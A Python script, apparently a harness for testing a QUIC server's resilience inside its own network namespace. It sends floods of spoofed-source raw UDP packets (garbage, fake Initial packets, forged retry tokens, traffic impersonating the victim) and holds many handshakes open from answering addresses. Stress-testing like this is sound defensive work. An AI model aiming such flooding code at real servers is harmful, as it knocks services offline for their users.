"""Attacks a port on the loopback of an own network namespace: with made up sources, or (`strangers`) from real addresses
that answer the address check and then keep their handshake open."""
import os, random, socket, struct, sys, time

kind, port, victim, seconds, rate = sys.argv[1], int(sys.argv[2]), int(sys.argv[3]), float(sys.argv[4]), int(sys.argv[5])
TARGET = socket.inet_aton("127.0.0.1")
QUIC_V1 = bytes([0, 0, 0, 1])
RETRY_TOKENS = [b"\xb6", b"\xb7", b"\xb8"]


def strangers():
    """`rate` is the number of addresses. Each takes all the places that one address gets, again and again."""
    peers = [socket.socket(socket.AF_INET, socket.SOCK_DGRAM) for _ in range(rate)]
    for i, peer in enumerate(peers):
        peer.bind((f"10.66.{i // 250}.{i % 250 + 1}", 0))
        peer.connect(("10.0.0.1", port))
        peer.setblocking(False)
    end, tokens = time.monotonic() + seconds, 0
    while time.monotonic() < end:
        for peer in peers:
            peer.send(first(b""))
        time.sleep(0.1)
        for peer in peers:
            try:
                while True:
                    data = peer.recv(2048)
                    if data[0] & 0xF0 == 0xF0 and data[1:5] == QUIC_V1:
                        at = 6 + data[5]
                        name, token = data[at + 1 : at + 1 + data[at]], data[at + 1 + data[at] : -16]
                        peer.send(first(token, name))
                        tokens += 1
            except (BlockingIOError, ConnectionRefusedError):
                pass
    print(tokens)


def packet(source, source_port, data):
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 28 + len(data), 0, 0, 64, 17, 0, source, TARGET)
    return ip + struct.pack("!HHHH", source_port, port, 8 + len(data), 0) + data


def stranger():
    return bytes([127, random.randrange(2, 255), random.randrange(256), random.randrange(1, 255)]), random.randrange(1024, 65535)


def first(token, name=None):
    name = name or os.urandom(8)
    size = struct.pack("!H", 0x4000 | len(token)) if token else b"\0"
    head = bytes([0xC0 | random.randrange(16)]) + QUIC_V1 + bytes([len(name)]) + name + b"\x08" + os.urandom(8) + size + token
    left = 1200 - len(head) - 2
    return head + struct.pack("!H", 0x4000 | left) + os.urandom(left)


def noise():
    return os.urandom(random.randrange(1, 1400))


def made():
    if kind == "garbage":
        return packet(*stranger(), noise())
    if kind == "peer":
        return packet(TARGET, victim, noise() if random.random() < 0.5 else bytes([0x40 | random.randrange(64)]) + os.urandom(random.randrange(20, 1300)))
    return packet(*stranger(), first(RETRY_TOKENS[random.randrange(len(RETRY_TOKENS))] + os.urandom(80) if kind == "token" else b""))


if kind == "strangers":
    strangers()
    sys.exit()
raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
ready = [made() for _ in range(20000)]
began, sent = time.monotonic(), 0
while time.monotonic() < began + seconds:
    for data in random.sample(ready, 100):
        raw.sendto(data, ("127.0.0.1", 0))
    sent += 100
    time.sleep(max(0, began + sent / rate - time.monotonic()))
print(sent)
